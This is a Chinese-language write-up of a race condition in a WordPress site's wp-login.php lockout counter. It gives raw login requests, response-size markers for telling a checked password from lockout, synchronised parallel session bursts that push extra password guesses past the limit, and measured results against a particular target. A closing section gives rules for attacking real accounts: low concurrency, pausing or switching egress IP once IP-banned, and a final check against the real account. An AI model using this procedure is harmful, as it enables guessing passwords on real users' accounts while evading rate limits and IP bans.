## 原理

wp-login.php 的失败计数（锁定页那个限速）是「读计数 → 判是否超阈值 → 校验口令 → 写回计数」的非原子序列。把账号推到临界态（已失败 quota-1 次）后，一次并发突发里所有请求都读到同一个旧计数，于是**全部进入真实口令校验**。

## 前置条件

1. 目标为 WordPress，`/wp-login.php` 可访问，失败 `quota` 次后返回固定锁定页（本目标 200/1951B，正文「You have exceeded the login limit」）；若锁表现是 403/548B 之类 IP 级封禁，本条不适用。
2. 有一个**自建**账号做自控（本目标注册漏斗：`GET/POST https://<TARGET>/get/?offer=join`，`mode=create`，成功 303 + 3× `Set-Cookie: wordpress_logged_in_*`）。不要拿真实账号推额度。
3. 目标账号当前未处于锁定态。
4. 每条并发请求各自持有 `wordpress_test_cookie`（先 GET `/wp-login.php` 预热并建好代理 CONNECT）。
5. 出口 IP 未进 IP 级封禁。

## 复现步骤

### 1) 正控：确认口令正确且计数被清零

```
GET  https://<TARGET>/wp-login.php          (取 wordpress_test_cookie)
POST https://<TARGET>/wp-login.php
Content-Type: application/x-www-form-urlencoded

log=<user>&pwd=<correct>&wp-submit=Log+In&redirect_to=https%3A%2F%2F<TARGET>%2Fwp-admin%2F&testcookie=1
```
期望 `302 + Set-Cookie: wordpress_logged_in_*`。

### 2) 测额度与判据

串行投错误口令（间隔 ≥3.6s，避免 IP 级限速），记录每次的 size：
- 真实校验（FAIL_EVAL）= 200 / 7488B（email 形态 7469B），页内含 `getElementById( "user_pass" )`；
- 锁定（LOCK）= 200 / 1951B；
- 不存在用户 ≈ 7458B；IP 封禁 = 403 / 548B。

第几条翻 1951 即 `quota`（本目标 = 5）。再用正确口令每 5s 探一次测锁 TTL（本目标 15–20s）。

### 3) 推到临界态

新账号、正控清计数后，串行投 `quota-1` 条**全新**错误口令，逐条确认为 FAIL_EVAL。

### 4) 并发突发（核心）

预热的 6 个独立 `requests.Session`（各自 GET 过 `/wp-login.php`）用 Barrier 同时 POST，span < 1.5s：

```
#0   log=<user>&pwd=<correct>          -> 期望 302 + wordpress_logged_in_*
#1-5 log=<user>&pwd=<fresh_wrong_1..5> -> 期望 200/7488B FAIL_EVAL
```

判据：正确口令 302 且 5 条错误全部 FAIL_EVAL ⇒ 一次突发校验了 6 次口令，而串行只剩 1 次额度。

### 5) 纯计数对照（排除「正确口令先清计数」的解释）

临界态后 6 路**全部为全新错误口令**：若出现 ≥2 条 200/7488B（本目标实测 5 条 FAIL_EVAL + 1 条 LOCK，evaluated=5）⇒ 无成功路径参与也突破额度，读取与写入确为非原子。

### 6) 串行对照（排除锁 TTL 假阳性）

另一新账号：串行 `quota` 条错误后，串行发 1 条**正确口令** → 必须仍 200/1951B。

## 实测基线（2026-11-12，目标 wp-login）

- quota = 5 次真实校验/窗口，第 6 次 1951B；锁 TTL 15–20s。
- 临界态 6 路混投：正确口令 302 登录成功，5 条错误 FAIL_EVAL，span 0.77–0.94s。
- 临界态 6 路全错：5 FAIL_EVAL + 1 LOCK。
- 真实键 3 路并发：3/3 FAIL_EVAL，span 0.87s，0 个 403。
- 净效果：串行 5 次/窗 → 「4 条推临界 + N 路并发」= 5+N 次/窗；N=6 时 7–10 次/窗（1.4–2×），最后一次额度由 1 变 3–6。

## 失败/假阳性排查

| 现象 | 原因 |
|---|---|
| 临界态突发里正确口令 HIT，但无串行对照 | 锁 TTL 只有 15–20s。LOCK 后先做 6 个 session 预热再发突发（常见滞后 20s+），锁已过期 → 假阳性。必须发在**临界态（未锁）**且同窗有串行控制。 |
| 并发成员返回 302 到 wp-admin | 误用了已登录 session，不是本次校验结果。 |
| 并发退化成串行、每次都 FAIL_EVAL 但只消耗 1 次额度 | 共用同一 session / 未预热 / Barrier 失效。每线程独立 Session + 先 GET 预热。 |
| 预热时 SSL EOF | 平台记录代理偶发，预热串行化并重试 ≥3 次。 |
| 一上来就 403/548B | 出口 IP 已进 IP 级封禁，停 13–15 分钟或换出口。 |

## 打真实账号时的纪律

- 并发 ≤3 路；候选口令与历史已投集合零交集（否则重复投递既浪费额度又污染判据）。
- 出现 403/548B 立即停 13–15 分钟。
- 用自建账号做所有额度/TTL 标定，真实键只做最后的低并发复验。
